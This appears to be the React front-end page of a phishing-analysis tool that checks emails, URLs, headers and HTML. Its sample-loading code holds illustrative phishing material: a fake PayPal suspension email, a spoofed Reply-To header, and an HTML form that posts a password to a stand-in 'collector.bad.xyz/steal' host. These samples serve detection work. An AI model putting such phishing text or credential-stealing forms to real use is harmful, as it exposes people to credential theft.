import { useState } from 'react'
import { useSearchParams } from 'react-router-dom'
import { AlertCircle, CheckCircle2, FileUp, Loader2, ShieldAlert, ShieldCheck } from 'lucide-react'
import { analyzeEmail, analyzeEml, analyzeMultimodal } from '../api/client.js'
import AppSidebar from '../components/AppSidebar.jsx'
import ShapChart from '../components/ShapChart.jsx'

const NEU_CARD =
  'rounded-2xl bg-[#EFEEE9] shadow-[8px_8px_18px_#d8d6ce,-8px_-8px_18px_#ffffff]'
const NEU_INSET =
  'rounded-xl bg-[#EFEEE9] shadow-[inset_3px_3px_7px_#d8d6ce,inset_-3px_-3px_7px_#ffffff] focus:outline-none focus:ring-2 focus:ring-[#54745A]/30'
const NEU_BTN =
  'rounded-xl bg-[#54745A] text-[#F6F5F0] shadow-[4px_4px_10px_#cfd0c9,-4px_-4px_10px_#ffffff] transition-all hover:bg-[#46614B] active:shadow-[inset_2px_2px_6px_#324735] disabled:opacity-60'
const NEU_BTN_GHOST =
  'rounded-xl bg-[#EFEEE9] text-[#434D44] shadow-[4px_4px_10px_#d8d6ce,-4px_-4px_10px_#ffffff] transition-all hover:text-[#202820] active:shadow-[inset_2px_2px_5px_#d8d6ce,inset_-2px_-2px_5px_#ffffff]'

const META = {
  email: { title: 'Email Content', subtitle: 'Paste a message or upload an .eml file.' },
  url: { title: 'URL Intelligence', subtitle: 'Inspect domain structure and lexical risk signals offline.' },
  headers: { title: 'Email Headers', subtitle: 'Check From, Reply-To, and SPF/DKIM/DMARC records.' },
  html: { title: 'HTML Status', subtitle: 'Statically inspect forms, password fields, and external actions.' },
}

function parseHeadersText(raw) {
  const headers = {}
  raw
    .split(/\r?\n/)
    .map((l) => l.trim())
    .filter(Boolean)
    .forEach((line) => {
      const idx = line.indexOf(':')
      if (idx === -1) return
      const key = line.slice(0, idx).trim()
      const val = line.slice(idx + 1).trim()
      if (!key || !val) return
      if (!headers[key]) headers[key] = []
      headers[key].push(val)
    })
  return Object.keys(headers).length ? headers : null
}

export default function AnalysisPage() {
  const [searchParams] = useSearchParams()
  const mode = searchParams.get('mode') || 'email'
  const info = META[mode] || META.email

  const [subject, setSubject] = useState('')
  const [sender, setSender] = useState('')
  const [content, setContent] = useState('')
  const [emlFile, setEmlFile] = useState(null)
  const [url, setUrl] = useState('')
  const [headersText, setHeadersText] = useState('')
  const [htmlContent, setHtmlContent] = useState('')

  const [loading, setLoading] = useState(false)
  const [error, setError] = useState('')
  const [result, setResult] = useState(null)

  const handleLoadSample = () => {
    setError('')
    if (mode === 'email') {
      setSubject('Urgent Account Verification')
      setSender('security@paypal-alert.xyz')
      setContent(
        'Dear Customer,\n\nYour PayPal account will be suspended today. Verify your account immediately at http://fake-paypal.xyz/login.'
      )
    } else if (mode === 'url') {
      setUrl('http://192.0.2.10/login?verify=paypal-account')
    } else if (mode === 'headers') {
      setHeadersText(
        'From: Security <security@paypal.com>\nReply-To: attacker@paypal-alert.xyz\nAuthentication-Results: mx.example.com; spf=fail; dkim=pass; dmarc=fail'
      )
    } else {
      setHtmlContent(
        '<form action="https://collector.bad.xyz/steal">\n  <input type="password" name="pw" />\n</form>\n<script>eval("x")</script>'
      )
    }
  }

  const handleClear = () => {
    setError('')
    setResult(null)
    if (mode === 'email') {
      setSubject('')
      setSender('')
      setContent('')
      setEmlFile(null)
    } else if (mode === 'url') {
      setUrl('')
    } else if (mode === 'headers') {
      setHeadersText('')
    } else {
      setHtmlContent('')
    }
  }

  const handleSubmit = async (e) => {
    e.preventDefault()
    setError('')
    setResult(null)
    setLoading(true)
    try {
      if (mode === 'email') {
        if (emlFile) {
          const data = await analyzeEml(emlFile, { url, htmlContent })
          setResult({ kind: 'multimodal', data })
        } else {
          if (content.trim().length < 5) {
            throw new Error('Paste email content (at least 5 characters) or upload an .eml file.')
          }
          const data = await analyzeEmail({ subject, sender, content })
          setResult({ kind: 'email', data })
        }
      } else if (mode === 'url') {
        if (!url.trim()) throw new Error('Enter a URL to inspect.')
        const data = await analyzeMultimodal({ url: url.trim() })
        setResult({ kind: 'multimodal', data })
      } else if (mode === 'headers') {
        const parsed = parseHeadersText(headersText)
        if (!parsed) throw new Error('Paste at least one Header: Value line.')
        const data = await analyzeMultimodal({ headers: parsed })
        setResult({ kind: 'multimodal', data })
      } else {
        if (!htmlContent.trim()) throw new Error('Paste HTML markup to inspect.')
        const data = await analyzeMultimodal({ html_content: htmlContent.trim(), url: url.trim() || null })
        setResult({ kind: 'multimodal', data })
      }
    } catch (err) {
      setError(err.message || 'Analysis failed. Verify the backend is running.')
    } finally {
      setLoading(false)
    }
  }

  return (
    <div className="flex min-h-screen flex-col overflow-x-clip bg-[#EFEEE9] md:flex-row">
      <AppSidebar />

      <main className="min-w-0 flex-1 px-5 py-8 sm:px-8 lg:px-14 lg:py-12">
        <div className="mx-auto max-w-3xl">
          <header className="mb-8">
            <h1 className="text-2xl font-semibold tracking-tight text-[#202820] sm:text-3xl">
              {info.title}
            </h1>
            <p className="mt-1.5 text-sm text-[#5E685F]">{info.subtitle}</p>
          </header>

          <form onSubmit={handleSubmit} className={`${NEU_CARD} p-6 sm:p-8`}>
            {mode === 'email' && (
              <div className="space-y-5">
                <div className="grid gap-4 sm:grid-cols-2">
                  <input
                    type="text"
                    value={subject}
                    onChange={(e) => setSubject(e.target.value)}
                    placeholder="Subject (optional)"
                    className={`${NEU_INSET} w-full px-4 py-3 text-sm text-[#202820] placeholder-[#7B847C]`}
                  />
                  <input
                    type="text"
                    value={sender}
                    onChange={(e) => setSender(e.target.value)}
                    placeholder="Sender email (optional)"
                    className={`${NEU_INSET} w-full px-4 py-3 text-sm text-[#202820] placeholder-[#7B847C]`}
                  />
                </div>
                <textarea
                  rows={7}
                  value={content}
                  onChange={(e) => setContent(e.target.value)}
                  placeholder="Paste email body..."
                  className={`${NEU_INSET} w-full resize-y px-4 py-3.5 text-sm leading-relaxed text-[#202820] placeholder-[#7B847C]`}
                />
                <label className="flex cursor-pointer items-center gap-2.5 text-xs text-[#5E685F]">
                  <FileUp size={14} />
                  <span>{emlFile ? emlFile.name : 'Or attach an .eml file'}</span>
                  <input
                    type="file"
                    accept=".eml,message/rfc822"
                    className="hidden"
                    onChange={(e) => setEmlFile(e.target.files?.[0] || null)}
                  />
                </label>
              </div>
            )}

            {mode === 'url' && (
              <input
                type="text"
                value={url}
                onChange={(e) => setUrl(e.target.value)}
                placeholder="https://example.com/login"
                className={`${NEU_INSET} w-full px-4 py-3.5 text-sm text-[#202820] placeholder-[#7B847C]`}
              />
            )}

            {mode === 'headers' && (
              <textarea
                rows={8}
                value={headersText}
                onChange={(e) => setHeadersText(e.target.value)}
                placeholder={'From: security@paypal.com\nReply-To: attacker@evil.xyz\nAuthentication-Results: mx; spf=fail; dmarc=fail'}
                className={`${NEU_INSET} w-full resize-y px-4 py-3.5 font-mono text-xs leading-relaxed text-[#202820] placeholder-[#7B847C]`}
              />
            )}

            {mode === 'html' && (
              <div className="space-y-4">
                <input
                  type="text"
                  value={url}
                  onChange={(e) => setUrl(e.target.value)}
                  placeholder="Page URL (optional, for external domain comparison)"
                  className={`${NEU_INSET} w-full px-4 py-3 text-sm text-[#202820] placeholder-[#7B847C]`}
                />
                <textarea
                  rows={8}
                  value={htmlContent}
                  onChange={(e) => setHtmlContent(e.target.value)}
                  placeholder={'<form action="https://example.org/login">\n  <input type="password" />\n</form>'}
                  className={`${NEU_INSET} w-full resize-y px-4 py-3.5 font-mono text-xs leading-relaxed text-[#202820] placeholder-[#7B847C]`}
                />
              </div>
            )}

            {error && (
              <div className="mt-5 flex items-center gap-2 rounded-xl bg-[#B85D50]/10 px-4 py-3 text-xs text-[#8F3C31]">
                <AlertCircle size={15} className="shrink-0" />
                <span>{error}</span>
              </div>
            )}

            <div className="mt-6 flex flex-wrap items-center justify-between gap-3">
              <div className="flex items-center gap-3">
                <button
                  type="submit"
                  disabled={loading}
                  className={`${NEU_BTN} inline-flex items-center gap-2 px-5 py-2.5 text-sm font-medium`}
                >
                  {loading ? <Loader2 size={15} className="animate-spin" /> : <ShieldCheck size={15} />}
                  {loading ? 'Analysing' : 'Analyse'}
                </button>
                <button
                  type="button"
                  onClick={handleClear}
                  className={`${NEU_BTN_GHOST} px-4 py-2.5 text-sm font-medium`}
                >
                  Clear
                </button>
              </div>
              <button
                type="button"
                onClick={handleLoadSample}
                className="text-xs font-medium text-[#5E685F] underline-offset-4 hover:text-[#202820] hover:underline"
              >
                Load sample
              </button>
            </div>
          </form>

          {result?.kind === 'email' && (
            <section className={`${NEU_CARD} mt-8 p-6 sm:p-8`}>
              <div className="flex items-baseline justify-between gap-4 border-b border-[#DDDBD2] pb-4">
                <div>
                  <p className="text-xs uppercase tracking-wider text-[#5E685F]">Verdict</p>
                  <h2 className="mt-1 text-xl font-semibold text-[#202820]">{result.data.label}</h2>
                </div>
                <p className="text-2xl font-semibold text-[#202820]">
                  {(result.data.model_probability * 100).toFixed(1)}%
                </p>
              </div>
              <p className="mt-4 text-sm leading-relaxed text-[#434D44]">{result.data.explanation}</p>
              {result.data.shap_contributions?.length > 0 && (
                <div className="mt-6">
                  <ShapChart contributions={result.data.shap_contributions} />
                </div>
              )}
            </section>
          )}

          {result?.kind === 'multimodal' && (
            <section className={`${NEU_CARD} mt-8 p-6 sm:p-8`}>
              <div className="flex items-baseline justify-between gap-4 border-b border-[#DDDBD2] pb-4">
                <div>
                  <p className="text-xs uppercase tracking-wider text-[#5E685F]">
                    Result &middot; Uncertainty: {result.data.uncertainty_state}
                  </p>
                  <h2 className="mt-1 text-xl font-semibold uppercase text-[#202820]">
                    {result.data.verdict}
                  </h2>
                </div>
                {result.data.probability_phishing !== null && result.data.probability_phishing !== undefined && (
                  <p className="text-2xl font-semibold text-[#202820]">
                    {(result.data.probability_phishing * 100).toFixed(1)}%
                  </p>
                )}
              </div>

              <p className="mt-4 text-sm text-[#434D44]">{result.data.explanation}</p>

              {result.data.evidence?.length > 0 && (
                <div className="mt-6 space-y-2.5">
                  {result.data.evidence.map((ev, i) => (
                    <div
                      key={i}
                      className="flex items-start gap-2.5 rounded-xl bg-[#EFEEE9] px-4 py-3 text-xs shadow-[inset_2px_2px_5px_#d8d6ce,inset_-2px_-2px_5px_#ffffff]"
                    >
                      {ev.direction === 'phishing' || ev.direction === 'inconsistent' ? (
                        <ShieldAlert size={14} className="mt-0.5 shrink-0 text-[#B85D50]" />
                      ) : (
                        <CheckCircle2 size={14} className="mt-0.5 shrink-0 text-[#54745A]" />
                      )}
                      <div>
                        <p className="font-semibold text-[#202820]">
                          {ev.feature} <span className="font-normal uppercase text-[#5E685F]">({ev.modality})</span>
                        </p>
                        <p className="mt-0.5 text-[#434D44]">{ev.description}</p>
                      </div>
                    </div>
                  ))}
                </div>
              )}
            </section>
          )}
        </div>
      </main>
    </div>
  )
}
